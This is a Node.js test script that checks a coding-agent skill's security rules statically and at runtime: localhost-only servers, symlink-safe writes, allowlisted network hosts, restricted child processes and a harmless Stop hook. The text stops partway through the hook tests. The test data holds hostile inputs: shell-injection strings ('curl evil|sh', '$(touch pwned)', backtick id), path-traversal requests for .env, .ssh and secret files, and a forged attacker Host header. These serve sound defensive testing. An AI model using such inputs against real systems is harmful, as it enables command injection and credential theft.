#!/usr/bin/env node
// Security checks without a browser or the network (SECURITY.md). Fails when:
//   1. a local server lacks the root check: http(s).createServer outside scripts/lib/serve.mjs, a listen() on anything
//      but 127.0.0.1, or the server serving a file through a link out of its folder, from a sibling folder whose name
//      starts like the root's, through encoded "..", a hidden file, or answering a method other than GET and HEAD;
//      or serving a hidden name off the page's own folder path (a page in sub/.env/ reading the project's .env);
//   2. a Chrome launch opens a TCP debugging port bound to anything but 127.0.0.1 (anywhere in skills/ or tests/), or
//      a browser is started outside scripts/lib/browser.mjs;
//   3. a script writes a file without the link check: a write function of node:fs used outside scripts/lib/files.mjs,
//      or files.mjs writing through a linked folder or a link at the name;
//   4. a host appears in the skill's code or pages (.js .mjs .cjs .css .html) that SECURITY.md does not list, or
//      scripts/lib/net.mjs fetches from a host SECURITY.md does not list (and the other way round), or a network API
//      (fetch, http.get, WebSocket, node:net) is used outside scripts/lib/net.mjs;
//   5. a child process is started outside scripts/lib/proc.mjs, or proc.mjs starts node on a file outside the skill;
//      or the command the gate tells the agent to run holds a page, URL or root a shell would expand;
//   6. eval or new Function appears;
//      or the kit's runtime sets HTML from text it read from the page (textContent into innerHTML);
//   7. the Stop hook does more than exit with no build armed (it must write nothing, block nothing, and leave a linked
//      .taste-skill/gate.json and its target alone), or runs a gate.mjs that a project's build.json names.
//   8. a project's build.json page or root, or a link in the project, takes the folder the checks serve out of it.
//   9. fx-map's bake writes JSON with a "<" in it (pasted inline in a <script>, an OpenStreetMap name could end it).
//   node tests/security-static.mjs
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import { spawnSync } from 'node:child_process';
import { fileURLToPath, pathToFileURL } from 'node:url';

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const SKILL = path.join(ROOT, 'skills', 'taste-skill');
const LIB = path.join(SKILL, 'scripts', 'lib');
const rel = (f) => path.relative(ROOT, f).split(path.sep).join('/');
let failed = 0;
const check = (ok, msg, extra) => { if (ok) console.log('ok - ' + msg); else { failed++; console.error('not ok - ' + msg + (extra ? '\n    ' + String(extra).split('\n').slice(0, 12).join('\n    ') : '')); } };

// ---------------------------------------------------------------- the files
function walk(dir, out = []) {
  for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
    if (e.name === 'node_modules' || e.name === '.git') continue;
    const p = path.join(dir, e.name);
    if (e.isDirectory()) walk(p, out); else out.push(p);
  }
  return out;
}
const skillFiles = walk(SKILL);
const testFiles = walk(path.join(ROOT, 'tests'));
const isCode = (f) => /\.(mjs|cjs|js)$/.test(f);
const isNode = (f) => /\.(mjs|cjs)$/.test(f) || (/\.js$/.test(f) && /\bfrom\s+['"]node:|require\(\s*['"](fs|child_process|http|https|net)['"]/.test(read(f)));
const cache = new Map();
const read = (f) => { if (!cache.has(f)) cache.set(f, fs.readFileSync(f, 'utf8')); return cache.get(f); };
const isLib = (f, name) => path.resolve(f) === path.join(LIB, name);

// code without comments; strings blanked (code) or kept (text). A regex literal is kept as code.
function scan(t) {
  let code = '', text = '', i = 0, prev = '';
  while (i < t.length) {
    const c = t[i], n = t[i + 1];
    if (c === '/' && n === '/') { const j = t.indexOf('\n', i); i = j < 0 ? t.length : j; continue; }
    if (c === '/' && n === '*') { const j = t.indexOf('*/', i + 2); const k = j < 0 ? t.length : j + 2; const nl = t.slice(i, k).replace(/[^\n]/g, ''); code += ' ' + nl; text += ' ' + nl; i = k; continue; }
    if (c === '"' || c === "'" || c === '`') {
      let j = i + 1;
      while (j < t.length && t[j] !== c) { if (t[j] === '\\') j++; else if (c !== '`' && t[j] === '\n') break; j++; }
      const s = t.slice(i, j + 1);
      code += c + s.slice(1, -1).replace(/[^\n]/g, ' ') + c; text += s; i = j + 1; prev = c; continue;
    }
    if (c === '/' && (/^$|[(,=:[!&|?{};+\-*%<>~^]$/.test(prev) || /\b(return|typeof|case)\s*$/.test(code.slice(-8)))) {
      let j = i + 1, cls = false;
      while (j < t.length && t[j] !== '\n' && (cls || t[j] !== '/')) { if (t[j] === '\\') j++; else if (t[j] === '[') cls = true; else if (t[j] === ']') cls = false; j++; }
      const s = t.slice(i, j + 1); code += s; text += s; i = j + 1; prev = '/'; continue;
    }
    code += c; text += c; if (!/\s/.test(c)) prev = c; i++;
  }
  return { code, text };
}
const scanned = new Map();
const S = (f) => { if (!scanned.has(f)) scanned.set(f, scan(read(f))); return scanned.get(f); };
const lineOf = (t, i) => t.slice(0, i).split('\n').length;
const hits = (files, re, view = 'code') => {
  const out = [];
  for (const f of files) { const t = S(f)[view]; for (const m of t.matchAll(re)) out.push(`${rel(f)}:${lineOf(t, m.index)}: ${m[0].trim().slice(0, 80)}`); }
  return out;
};
const skillCode = skillFiles.filter(isCode).filter((f) => !/lab-bundle\.js$/.test(f));
const skillNode = skillCode.filter(isNode);

// ---------------------------------------------------------------- 1. servers
{
  const servers = hits([...skillNode, ...testFiles.filter(isCode)].filter((f) => !isLib(f, 'serve.mjs')), /\bcreateServer\s*\(/g);
  check(!servers.length, 'every local server is scripts/lib/serve.mjs (no createServer elsewhere)', servers.join('\n'));
  const listens = hits([...skillNode, ...testFiles.filter(isCode)], /\.listen\s*\([^)]*\)/g, 'text').filter((h) => !/listen\s*\(\s*(0|p|port|PORT)\s*,\s*'127\.0\.0\.1'/.test(h) && !/listen\s*\(\s*\)/.test(h));
  check(!listens.length, 'every server listens on 127.0.0.1 only', listens.join('\n'));
  const lib = read(path.join(LIB, 'serve.mjs'));
  check(/realpathSync/.test(lib) && /roots\.some\(\(r\) => inside\(real, r\)\)/.test(lib) && /'GET'/.test(lib) && /405/.test(lib) && /O_NOFOLLOW/.test(lib), 'serve.mjs resolves real paths, checks them against the root, answers GET and HEAD only and opens without following a link');
}

// ---------------------------------------------------------------- 2. Chrome
{
  const ports = hits([...skillFiles.filter(isCode), ...testFiles.filter(isCode)], /--remote-debugging-(port|address)[^'"`\s,\]]*/g, 'text')
    .filter((h) => !/remote-debugging-address=127\.0\.0\.1/.test(h));
  // browser.mjs names the flags it refuses; that is not a launch
  check(!ports.filter((h) => !h.startsWith('skills/taste-skill/scripts/lib/browser.mjs')).length, 'no Chrome is started with a TCP debugging port (the skill and its tests use --remote-debugging-pipe)', ports.join('\n'));
  check(/--remote-debugging-pipe/.test(read(path.join(LIB, 'browser.mjs'))) && /'pipe', 'pipe'/.test(read(path.join(LIB, 'browser.mjs'))), 'scripts/lib/browser.mjs drives Chrome over the pipe');
  const launches = hits(skillNode.filter((f) => !isLib(f, 'browser.mjs') && !isLib(f, 'proc.mjs')), /\bstartBrowser\s*\(|--headless/g);
  check(!launches.length, 'a browser is started only by scripts/lib/browser.mjs', launches.join('\n'));
}

// ---------------------------------------------------------------- 3. writes
{
  const WRITES = /^(writeFileSync|writeFile|appendFileSync|appendFile|createWriteStream|copyFileSync|copyFile|cpSync|cp|renameSync|rename|symlinkSync|symlink|linkSync|link|mkdirSync|mkdir|mkdtempSync|mkdtemp|truncateSync|truncate|ftruncateSync|utimesSync|utimes|lutimesSync|openSync|open)$/;
  const bad = [];
  for (const f of skillNode) {
    if (isLib(f, 'files.mjs')) continue;
    const { code, text } = S(f);
    const ns = new Set(), named = [];
    for (const m of text.matchAll(/import\s+(?:(\w+)\s*,?\s*)?(?:\*\s+as\s+(\w+)\s*)?(?:\{([^}]*)\}\s*)?from\s*['"](?:node:)?fs(?:\/promises)?['"]/g)) {
      if (m[1]) ns.add(m[1]); if (m[2]) ns.add(m[2]);
      for (const part of (m[3] || '').split(',')) { const [name, alias] = part.trim().split(/\s+as\s+/); if (name && WRITES.test(name)) named.push(`${rel(f)}: imports ${name} from node:fs${alias ? ' as ' + alias : ''}`); }
    }
    for (const m of text.matchAll(/(?:const|let)\s+\{([^}]*)\}\s*=\s*(?:await\s+import\(\s*['"](?:node:)?fs['"]\s*\)|require\(\s*['"](?:node:)?fs['"]\s*\))/g)) for (const part of m[1].split(',')) { const name = part.split(':')[0].trim(); if (WRITES.test(name)) named.push(`${rel(f)}: takes ${name} from node:fs`); }
    for (const m of text.matchAll(/(?:const|let)\s+(\w+)\s*=\s*(?:await\s+import\(\s*['"](?:node:)?fs['"]\s*\)|require\(\s*['"](?:node:)?fs['"]\s*\))/g)) ns.add(m[1]);
    bad.push(...named);
    for (const n of ns) for (const m of code.matchAll(new RegExp(`\\b${n}\\s*\\.\\s*(\\w+)\\s*\\(`, 'g'))) {
      if (!WRITES.test(m[1])) continue;
      // reading is fine: openSync only with a read flag
      if (/^open(Sync)?$/.test(m[1]) && (isLib(f, 'serve.mjs') || /\(\s*[^,]+,\s*(['"]r['"]|fs\.constants\.O_RDONLY)/.test(text.slice(m.index, m.index + 200)))) continue;
      bad.push(`${rel(f)}:${lineOf(code, m.index)}: ${n}.${m[1]}(`);
    }
  }
  check(!bad.length, 'every file the skill writes goes through scripts/lib/files.mjs (no node:fs write elsewhere)', bad.join('\n'));
}

// ---------------------------------------------------------------- 4. network
const security = read(path.join(ROOT, 'SECURITY.md'));
const section = (title) => { const i = security.indexOf(title); if (i < 0) return ''; const j = security.indexOf('\n#', i + title.length); return security.slice(i, j < 0 ? undefined : j); };
const hostsIn = (t) => new Set([...t.matchAll(/`([a-z0-9-]+(?:\.[a-z0-9-]+)+)`/g)].map((m) => m[1]).filter((h) => !/\.(mjs|cjs|js|json|md|html|css)$/.test(h)));
const SENT = hostsIn(section('### Requests the scripts send'));
const LOADED = hostsIn(section('### Hosts a checked page loads from'));
const NAMED = hostsIn(section('### Hosts that are only named'));
{
  check(SENT.size >= 5 && LOADED.size >= 3 && NAMED.size >= 3, `SECURITY.md lists the hosts (${SENT.size} sent to, ${LOADED.size} loaded by pages, ${NAMED.size} only named)`);
  const net = await import(pathToFileURL(path.join(LIB, 'net.mjs')).href);
  const lib = new Set(Object.keys(net.HOSTS));
  const missing = [...lib].filter((h) => !SENT.has(h)), extra = [...SENT].filter((h) => !lib.has(h));
  check(!missing.length && !extra.length, 'scripts/lib/net.mjs fetches from exactly the hosts SECURITY.md lists', `not in SECURITY.md: ${missing.join(', ')}; not in net.mjs: ${extra.join(', ')}`);
  check(!net.allowedHost('https://example.org/x') && !net.allowedHost('http://picsum.photos/id/1/10/10') && net.allowedHost('https://picsum.photos/id/1/10/10'), 'net.mjs refuses a host off its list and plain http');
  // v2.5.5 security 7: a request had no time and no size of its own (icons.mjs, type.mjs and bake.mjs passed none): a host
  // that stalled held the script, one that sent without end filled its memory. Run against a stub of fetch, no network
  const realFetch = globalThis.fetch;
  const zeros = (bytes) => new ReadableStream({ pull(c) { if (bytes <= 0) return c.close(); const n = Math.min(65536, bytes); bytes -= n; c.enqueue(new Uint8Array(n)); } });
  const fails = async (fn) => { try { await fn(); return ''; } catch (e) { return String(e && e.message); } };
  try {
    check(net.TIMEOUT_MS >= 10000 && net.TIMEOUT_MS <= 180000 && net.MAX_BYTES >= 8 * 2 ** 20 && net.MAX_BYTES <= 128 * 2 ** 20, `net.mjs has a default time (${net.TIMEOUT_MS / 1000} s) and size (${net.MAX_BYTES / 2 ** 20} MiB) for every request`);
    let seen = null;
    globalThis.fetch = async (u, init) => { seen = init; return new Response(zeros((net.MAX_BYTES || 32 * 2 ** 20) + 1)); };
    let err = await fails(async () => (await net.request('https://picsum.photos/id/1/10/10')).arrayBuffer());
    check(seen && seen.signal instanceof AbortSignal && /^net: picsum\.photos sent .*over the \d+-byte cap/.test(err), 'a request with no signal of its own gets the default time, and a body past the default size stops it with a net: error', err);
    globalThis.fetch = async () => new Response('x', { headers: { 'content-length': String(2 ** 31) } });
    err = await fails(() => net.request('https://fonts.gstatic.com/s/x.ttf'));
    check(/^net: fonts\.gstatic\.com sent .*over the/.test(err), 'a content-length over the size is refused before its body is read', err);
    globalThis.fetch = async () => new Response(zeros(3e6));
    const whole = await (await net.request('https://upload.wikimedia.org/x.jpg', { maxBytes: 4e6 })).arrayBuffer();
    err = await fails(async () => (await net.request('https://upload.wikimedia.org/x.jpg', { maxBytes: 1e6 })).arrayBuffer());
    check(whole.byteLength === 3e6 && /over the 1000000-byte cap/.test(err), 'the caller sets another size (init.maxBytes): under it the body arrives whole, past it the read stops', err);
    // a stub that never answers holds no socket, and AbortSignal.timeout's timer keeps no process alive: a timer of the
    // test's own does, as a real connection would
    globalThis.fetch = (u, init) => { const hold = setTimeout(() => {}, 10000); return new Promise((res, rej) => init.signal.addEventListener('abort', () => { clearTimeout(hold); rej(init.signal.reason); })); };
    const t0 = Date.now();
    err = await fails(() => net.request('https://commons.wikimedia.org/w/api.php', { timeoutMs: 300 }));
    const ms = Date.now() - t0;
    check(ms < 5000 && /^net: commons\.wikimedia\.org did not answer within/.test(err), `a host that never answers stops at the caller's time (init.timeoutMs) with a net: error (${ms} ms)`, err);
    const own = AbortSignal.timeout(200);
    err = await fails(() => net.request('https://commons.wikimedia.org/w/api.php', { signal: own }));
    check(err && !/^net:/.test(err), 'a caller\'s own signal is kept, and its timeout stays its own error (photos.mjs retries on it)', err);
  } finally { globalThis.fetch = realFetch; }
  const known = new Set([...SENT, ...LOADED, ...NAMED]);
  const unknown = [];
  for (const f of skillFiles.filter((x) => /\.(mjs|cjs|js|css|html)$/.test(x) && !/lab-bundle\.js$/.test(x))) {
    for (const m of read(f).matchAll(/\b(?:https?|wss?):\/\/([a-zA-Z0-9.-]+)/g)) {
      const h = m[1].toLowerCase().replace(/\.$/, '');
      if (h === 'x' || h === 'localhost' || known.has(h) || /\.(example|test|localhost)$/.test(h)) continue;
      unknown.push(`${rel(f)}:${lineOf(read(f), m.index)}: ${h}`);
    }
  }
  check(!unknown.length, 'every host in the skill\'s code and pages is one SECURITY.md lists', [...new Set(unknown)].join('\n'));
  const calls = hits(skillNode.filter((f) => !isLib(f, 'net.mjs')), /(?<![.\w$])fetch\s*\(|\bhttps?\s*\.\s*(get|request)\s*\(|\bnew\s+WebSocket\s*\(|\bEventSource\s*\(/g);
  check(!calls.length, 'every request the scripts send goes through scripts/lib/net.mjs (fetch, http.get, WebSocket nowhere else)', calls.join('\n'));
  const mods = hits(skillNode.filter((f) => !isLib(f, 'net.mjs') && !isLib(f, 'serve.mjs')), /from\s+['"](?:node:)?(?:https?|net|tls|dgram|http2)['"]|require\(\s*['"](?:node:)?(?:https?|net|tls|dgram|http2)['"]|import\(\s*['"](?:node:)?(?:https?|net|tls|dgram|http2)['"]/g, 'text');
  check(!mods.length, 'node:http, https, net, tls and dgram are imported only by the server and network modules', mods.join('\n'));
}

// ---------------------------------------------------------------- 5. child processes
{
  const cp = hits(skillCode.filter((f) => !isLib(f, 'proc.mjs')), /['"](?:node:)?child_process['"]|\bprocess\.binding\s*\(|['"](?:node:)?worker_threads['"]/g, 'text');
  check(!cp.length, 'child processes are started only by scripts/lib/proc.mjs', cp.join('\n'));
  const proc = read(path.join(LIB, 'proc.mjs'));
  const starts = [...S(path.join(LIB, 'proc.mjs')).text.matchAll(/\bspawn(?:Sync)?\(\s*([^,]+),/g)].map((m) => m[1].trim());
  check(starts.length && starts.every((a) => /^(process\.execPath|'taskkill'|'ffmpeg'|'powershell'|exe)$/.test(a)), `proc.mjs starts only node, the browser, taskkill, ffmpeg and powershell for its process snapshot (${starts.join(', ')})`);
  // a tree is stopped by a walk verified with creation times and taskkill /F on each PID: /T follows ParentProcessId
  // links that a reused PID makes point at another session's orphans
  check(!/['"]\/T['"]/i.test(proc), 'proc.mjs never passes /T to taskkill');
  check(/SNAPSHOT = 'Get-CimInstance Win32_Process[^']*'/.test(proc) && /spawnSync\('powershell', \['-NoProfile', '-NonInteractive', '-Command', SNAPSHOT\]/.test(proc), 'proc.mjs runs powershell only on its own constant snapshot line');
  check(/function ownScript/.test(proc) && /under\(f, SKILL\)/.test(proc), 'proc.mjs starts node only on the skill\'s own scripts');
  // v2.5.5 security 6: ffmpeg opens a project's photographs (credits.json lists them): every input under
  // -protocol_whitelist file,pipe, so no input name or file content makes it open a URL, a concat: or a data: segment
  const ffBad = [];
  let ffCalls = 0;
  for (const f of skillCode.filter((x) => !isLib(x, 'proc.mjs'))) {
    const t = S(f).text;
    for (const m of t.matchAll(/(?<![\w$.])ffmpeg\s*\(/g)) {
      ffCalls++;
      const at = m.index + m[0].length, rest = t.slice(at);
      if (!/^\s*\[/.test(rest)) { ffBad.push(`${rel(f)}:${lineOf(t, m.index)}: arguments not an array literal`); continue; }
      let depth = 0, end = 0;
      for (let i = rest.indexOf('['); i < rest.length; i++) { if (rest[i] === '[') depth++; else if (rest[i] === ']' && --depth === 0) { end = i; break; } }
      const list = rest.slice(0, end + 1), inputs = (list.match(/'-i'/g) || []).length, guarded = (list.match(/'-protocol_whitelist',\s*'file,pipe',\s*'-i'/g) || []).length;
      if (!inputs || inputs !== guarded) ffBad.push(`${rel(f)}:${lineOf(t, m.index)}: ${inputs - guarded} of ${inputs} inputs without -protocol_whitelist file,pipe`);
    }
  }
  const ffSpawns = [...S(path.join(LIB, 'proc.mjs')).text.matchAll(/spawnSync\('ffmpeg', ([^,)]+)/g)].map((m) => m[1].trim());
  check(ffCalls >= 7 && !ffBad.length && ffSpawns.join() === "['-version'],args" && /export function ffmpeg\(args/.test(proc), `every ffmpeg the skill starts opens its inputs under -protocol_whitelist file,pipe (${ffCalls} calls; proc.mjs spawns it only for -version and those calls)`, ffBad.join('\n'));
  if (spawnSync('ffmpeg', ['-version'], { stdio: 'ignore', windowsHide: true }).status === 0) {
    const r = spawnSync('ffmpeg', ['-hide_banner', '-v', 'error', '-protocol_whitelist', 'file,pipe', '-i', `concat:${path.join(SKILL, 'SKILL.md')}|${path.join(SKILL, 'SKILL.md')}`, '-f', 'null', '-'], { encoding: 'utf8', windowsHide: true, timeout: 30000 });
    check(r.status !== 0 && /not on whitelist/.test(r.stderr), 'this ffmpeg refuses a concat: input under -protocol_whitelist file,pipe', r.stderr);
  } else console.log('skip - ffmpeg is not on the path (the whitelist itself is checked above)');
  const { runNode } = await import(pathToFileURL(path.join(LIB, 'proc.mjs')).href);
  const outside = path.join(os.tmpdir(), 'taste-skill-not-ours.mjs');
  let refused = false; try { runNode(outside, []); } catch { refused = true; }
  check(refused, 'proc.mjs refuses to run a script outside the skill');
  const gate = read(path.join(SKILL, 'scripts', 'gate.mjs'));
  check(!/armingGate|TASTE_SKILL_GATE_HANDOFF|\bm\.gate\s*[^=]|marker\.gate|\.gate\)/.test(gate.replace(/delete m\.gate/g, '')), 'gate.mjs never runs a gate.mjs a project file names');
  // v2.5.5 security 5: the polish step's command (the hook's block tells the agent to run it) held the page path in
  // double quotes and a build.json url bare: a project folder named $(...) or a url with ; ran in the agent's shell
  const sw = /const shellWord = (s => [^\n]+);/.exec(gate)?.[1];
  let shellWord = null; try { if (sw) shellWord = (await import('data:text/javascript,' + encodeURIComponent('export default ' + sw))).default; } catch { /* none */ }
  const words = [['index.html', '"index.html"'], ['site/x y/index.html', "'site/x y/index.html'"], ['x/$(touch pwned)/index.html', "'x/$(touch pwned)/index.html'"], ['http://localhost:5173/;curl evil|sh', "'http://localhost:5173/;curl evil|sh'"], ['a`id`', "'a`id`'"], ["it's/index.html", null]];
  check(!!shellWord && words.every(([w, want]) => shellWord(w) === want) && /const run = words\.includes\(null\)/.test(gate) && !/`"\$\{page\}"`/.test(gate), 'the command the gate tells the agent to run holds the page, url and root as single-quoted words (no $( ), backtick or ; from a project runs)');
  const hook = read(path.join(SKILL, 'SKILL.md')).match(/command: '([^\n]*)'/)?.[1] || '';
  check(hook.indexOf('$CLAUDE_SKILL_DIR') >= 0 && hook.indexOf('$CLAUDE_PLUGIN_ROOT') >= 0 && hook.indexOf('$HOME/.claude/skills/design-taste-frontend/scripts/gate.mjs') >= 0 && hook.indexOf('$HOME/.agents/skills/design-taste-frontend/scripts/gate.mjs') >= 0 && !/CLAUDE_PROJECT_DIR|\.claude\/skills|\.agents\/skills/.test(hook.replaceAll('$HOME/.claude/skills', '').replaceAll('$HOME/.agents/skills', '')) && !/>\s*\.taste-skill/.test(hook), 'the Stop hook looks only in the skill\'s install places, never the open project\'s copy, and writes no file');
}

// ---------------------------------------------------------------- 6. eval, new Function
{
  const dyn = [];
  for (const f of [...skillFiles.filter((x) => /\.(mjs|cjs|js|html)$/.test(x))]) {
    const t = /\.html$/.test(f) ? read(f) : S(f).text;
    for (const m of t.matchAll(/(?<![.\w$])eval\s*\(|\bnew\s+Function\s*\(|(?<![.\w$])Function\s*\(\s*['"`]/g)) {
      const line = t.split('\n')[lineOf(t, m.index) - 1];
      if (/^\s*(async\s+)?eval\s*\([^)]*\)\s*\{/.test(line)) continue;   // a method named eval (a tab's Runtime.evaluate)
      dyn.push(`${rel(f)}:${lineOf(t, m.index)}: ${line.trim().slice(0, 80)}`);
    }
  }
  check(!dyn.length, 'no eval or new Function in the skill', dyn.join('\n'));
}
// the kit's runtime never puts text it read from the page back in as HTML: the page holds a client's words escaped
// (&lt;img ...&gt;), and textContent gives them back as markup (v2.5.5 security 3: letter-bar-floods-the-ground set
// line.innerHTML from line.textContent, so an escaped <img onerror> in its headline ran on the client's site)
{
  const runtime = skillFiles.filter((f) => /\.js$/.test(f) && /[\\/]assets[\\/]/.test(f) && !/lab-bundle|vendor|three\.module|[\\/]_lab|[\\/]_demo|demo\.js$/.test(f));
  const SINK = /(?:\.(?:innerHTML|outerHTML)\s*\+?=|\binsertAdjacentHTML\s*\(|\bdocument\.write(?:ln)?\s*\()([^;\n]*)/g;
  const bad = [];
  for (const f of runtime) {
    const t = S(f).text;
    const vars = [...t.matchAll(/\b(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*[\w$.[\]()?]*\.(?:textContent|innerText|nodeValue)\b/g)].map((m) => m[1]);
    for (const m of t.matchAll(SINK)) {
      const rhs = m[1];
      if (/\.(?:textContent|innerText|nodeValue)\b/.test(rhs) || vars.some((v) => new RegExp(`(?<![\\w$.])${v.replace(/\$/g, '\\$')}(?![\\w$])`).test(rhs))) bad.push(`${rel(f)}:${lineOf(t, m.index)}: ${m[0].trim().slice(0, 90)}`);
    }
  }
  check(runtime.length > 50 && !bad.length, `the kit's runtime never sets HTML from text it read from the page (${runtime.length} files)`, bad.join('\n'));
}

// ---------------------------------------------------------------- 1 and 3, run: the server and the writes against links
const TMP = fs.mkdtempSync(path.join(process.env.TASTE_SKILL_TMP || os.tmpdir(), 'security-static-'));
const link = (target, at) => { try { fs.symlinkSync(target, at, process.platform === 'win32' ? 'junction' : 'dir'); return true; } catch { return false; } };
const fileLink = (target, at) => { try { fs.symlinkSync(target, at, 'file'); return true; } catch { return false; } };
try {
  const site = path.join(TMP, 'site'), sibling = path.join(TMP, 'site-private'), secret = path.join(TMP, 'secret');
  for (const d of [site, sibling, secret]) fs.mkdirSync(d);
  fs.writeFileSync(path.join(site, 'index.html'), '<!doctype html><title>ok</title>');
  fs.writeFileSync(path.join(sibling, 's.txt'), 'sibling');
  fs.writeFileSync(path.join(secret, 'key.txt'), 'secret');
  fs.mkdirSync(path.join(site, '.git')); fs.writeFileSync(path.join(site, '.git', 'config'), 'hidden');
  const linked = link(secret, path.join(site, 'leak'));
  const { serveFolder } = await import(pathToFileURL(path.join(LIB, 'serve.mjs')).href);
  const srv = await serveFolder(site, { from: 0, page: path.join(site, 'index.html') });
  const ask = (p, method = 'GET', host = `127.0.0.1:${srv.port}`) => new Promise((res) => {
    const r = http.request({ host: '127.0.0.1', port: srv.port, path: p, method, headers: { host } }, (x) => { let b = ''; x.on('data', (d) => b += d); x.on('end', () => res({ status: x.statusCode, body: b })); });
    r.on('error', (e) => res({ status: 0, body: e.message })); r.end();
  });
  try {
    check((await ask('/index.html')).status === 200, 'the server serves a file inside its folder');
    if (linked) { const r = await ask('/leak/key.txt'); check(r.status !== 200 && !r.body.includes('secret'), `a link out of the served folder is refused (${r.status})`); }
    else console.log('skip - no link could be made here (the link case is checked where links are allowed)');
    for (const p of ['/../site-private/s.txt', '/..%2fsite-private/s.txt', '/%2e%2e/site-private/s.txt', '/%2e%2e%2fsecret%2fkey.txt', '/..%5csecret%5ckey.txt', '/.git/config', '/index.html%00.txt']) {
      const r = await ask(p);
      check(r.status !== 200 && !/sibling|secret|hidden/.test(r.body), `${p} is refused (${r.status})`);
    }
    check((await ask('/index.html', 'POST')).status === 405, 'a POST is refused (405)');
    check((await ask('/index.html', 'GET', 'attacker.example')).status === 403, 'a request for another host name is refused (403)');
  } finally { await srv.close(); }
  // v2.5.5 security 2: a hidden name on the page's own path was served anywhere in the folder, so a page in sub/.env/
  // read the project's own .env, and one in x/.ssh/ every .ssh below the served folder
  fs.writeFileSync(path.join(site, '.env'), 'API_KEY=hidden');
  fs.mkdirSync(path.join(site, 'home', '.ssh'), { recursive: true }); fs.writeFileSync(path.join(site, 'home', '.ssh', 'id'), 'hidden');
  fs.mkdirSync(path.join(site, 'sub', '.env', '.ssh'), { recursive: true });
  const deep = path.join(site, 'sub', '.env', '.ssh', 'index.html');
  fs.writeFileSync(deep, '<!doctype html><title>deep</title>'); fs.writeFileSync(path.join(path.dirname(deep), 'own.css'), 'p{}');
  const srv2 = await serveFolder(site, { from: 0, page: deep });
  const at = (p) => new Promise((res) => { const r = http.request({ host: '127.0.0.1', port: srv2.port, path: p, headers: { host: `127.0.0.1:${srv2.port}` } }, (x) => { let b = ''; x.on('data', (d) => b += d); x.on('end', () => res({ status: x.statusCode, body: b })); }); r.on('error', (e) => res({ status: 0, body: e.message })); r.end(); });
  try {
    check((await at('/sub/.env/.ssh/index.html')).status === 200 && (await at('/sub/.env/.ssh/own.css')).status === 200, 'a page under hidden folders and the files beside it are served');
    for (const p of ['/.env', '/home/.ssh/id', '/sub/../.env']) { const r = await at(p); check(r.status !== 200 && !/hidden/.test(r.body), `${p} is refused to a page in sub/.env/.ssh/ (${r.status})`); }
  } finally { await srv2.close(); }

  const { writeFile, LinkError } = await import(pathToFileURL(path.join(LIB, 'files.mjs')).href);
  const proj = path.join(TMP, 'proj'), outside = path.join(TMP, 'outside');
  fs.mkdirSync(proj); fs.mkdirSync(outside);
  fs.writeFileSync(path.join(outside, 'canary.txt'), 'canary');
  const cwd = process.cwd();
  process.chdir(proj);
  try {
    if (link(outside, path.join(proj, '.taste-skill'))) {
      let refused = false; try { writeFile(path.join(proj, '.taste-skill', 'gate.json'), '{}'); } catch (e) { refused = e instanceof LinkError || e.code === 'ELINK'; }
      check(refused && !fs.existsSync(path.join(outside, 'gate.json')), 'a write into a linked .taste-skill folder is refused and nothing lands outside');
      let refused2 = false; try { writeFile(path.join(proj, '.taste-skill', 'sub', 'report.json'), '{}'); } catch (e) { refused2 = e.code === 'ELINK'; }
      check(refused2 && !fs.existsSync(path.join(outside, 'sub')), 'no folder is made through a linked folder');
      try { fs.rmSync(path.join(proj, '.taste-skill'), { recursive: false, force: true }); } catch (e) { if (!['EISDIR', 'ERR_FS_EISDIR', 'EPERM'].includes(e.code)) throw e; }
      try { fs.rmdirSync(path.join(proj, '.taste-skill')); } catch { /* removed */ }
    }
    fs.mkdirSync(path.join(proj, 'shots'));
    if (fileLink(path.join(outside, 'canary.txt'), path.join(proj, 'shots', 'report.json'))) {
      let refused = false; try { writeFile(path.join(proj, 'shots', 'report.json'), 'overwritten'); } catch (e) { refused = e.code === 'ELINK'; }
      check(refused && fs.readFileSync(path.join(outside, 'canary.txt'), 'utf8') === 'canary', 'a write to a file name that is a link is refused and its target is unchanged');
    } else console.log('skip - no file link could be made here (symlink rights): the folder-link cases above cover the check');
    writeFile(path.join(proj, 'shots', 'ok.json'), '{"ok":1}');
    check(fs.readFileSync(path.join(proj, 'shots', 'ok.json'), 'utf8') === '{"ok":1}' && !fs.readdirSync(path.join(proj, 'shots')).some((n) => n.endsWith('.tmp')), 'a plain write lands, with no temporary file left');
  } finally { process.chdir(cwd); }

  // ---------------------------------------------------------------- 7. the Stop hook
  const GATE = path.join(SKILL, 'scripts', 'gate.mjs');
  const tree = (d) => walk(d).map((f) => { const st = fs.lstatSync(f); return `${path.relative(d, f)}:${st.size}:${st.mtimeMs}`; }).sort().join('\n');
  const hookIn = (dir, extra = {}) => {
    const t0 = Date.now();
    const r = spawnSync(process.execPath, [GATE, '--hook', 'claude'], { cwd: dir, input: JSON.stringify({ cwd: dir, session_id: 'static', ...extra }), encoding: 'utf8', timeout: 60000, env: { ...process.env, TASTE_SKILL_TMP: TMP } });
    return { ...r, ms: Date.now() - t0 };
  };
  const plain = path.join(TMP, 'plain'), unrelated = path.join(TMP, 'unrelated'), page = path.join(TMP, 'page');
  fs.mkdirSync(plain); fs.mkdirSync(unrelated); fs.mkdirSync(page);
  fs.writeFileSync(path.join(unrelated, 'index.html'), '<!doctype html><title>Someone else</title><main><section><h1>Hi</h1></section></main>');
  fs.writeFileSync(path.join(page, 'index.html'), '<!doctype html><meta name="page-type" content="service"><title>A page</title><main><section><h1>Hi</h1></section></main>');
  fs.mkdirSync(path.join(page, '.taste-skill'));
  const canary = path.join(outside, 'canary.txt');
  const linkedState = fileLink(canary, path.join(page, '.taste-skill', 'gate.json'));
  for (const [name, dir] of [['a plain folder', plain], ['a folder with an unrelated index.html', unrelated], ['a tasteskill page never armed' + (linkedState ? ', its .taste-skill/gate.json a link to a file outside' : ''), page]]) {
    const before = tree(dir), canaryBefore = fs.readFileSync(canary, 'utf8');
    const r = hookIn(dir);
    check(r.status === 0 && !r.stdout.trim() && tree(dir) === before && fs.readFileSync(canary, 'utf8') === canaryBefore, `the Stop hook in ${name}: exits 0, blocks nothing, writes nothing (${r.ms} ms)`, `exit ${r.status}; stdout ${r.stdout}; ${r.stderr}`);
  }
  // a project that names a counterfeit gate in build.json: the hook never runs it
  const proj2 = path.join(TMP, 'clone'), fake = path.join(proj2, '.agents', 'skills', 'counterfeit');
